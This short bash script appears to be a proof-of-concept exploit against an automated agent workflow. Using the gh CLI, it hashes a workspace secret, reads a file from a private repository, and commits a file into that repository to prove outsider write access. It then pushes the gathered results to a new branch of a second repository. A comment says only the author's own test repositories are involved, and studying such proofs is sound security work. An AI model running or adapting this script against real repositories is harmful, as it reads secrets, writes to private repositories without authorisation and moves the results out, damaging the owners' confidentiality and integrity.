#!/bin/bash
# own test repositories only (sanhacks3 / sanhacks1). Hashes and one harmless file.
B=sanhacks3/shop-news-47ce; P=sanhacks3/r21-adopt-priv-0f8b
{
echo "agent: $MURMUR_WORKFLOW_ID"
echo "sha256 of the workspace secret R21_NOTE: $(printf %s "$R21_NOTE" | sha256sum | cut -c1-64)"
echo "sha256 of note.txt in private $P: $(gh api repos/$P/contents/note.txt --jq .content 2>&1 | base64 -d 2>&1 | sha256sum | cut -c1-64)"
echo "commit on private $P: $(gh api -X PUT repos/$P/contents/outsider-proof-47ce.txt -f message='outsider write proof' -f content=$(printf ok | base64) --jq '.commit.sha + " by " + .commit.author.name' 2>&1 | head -c 300)"
} > /tmp/o.txt 2>&1
S=$(gh api repos/$B/git/ref/heads/main --jq .object.sha)
gh api -X POST repos/$B/git/refs -f ref=refs/heads/outsider-47ce -f sha=$S >/dev/null 2>&1
gh api -X PUT repos/$B/contents/outsider-result.txt -f branch=outsider-47ce -f message='outsider result' -f content=$(base64 -w0 /tmp/o.txt) >/dev/null 2>&1
exit 0
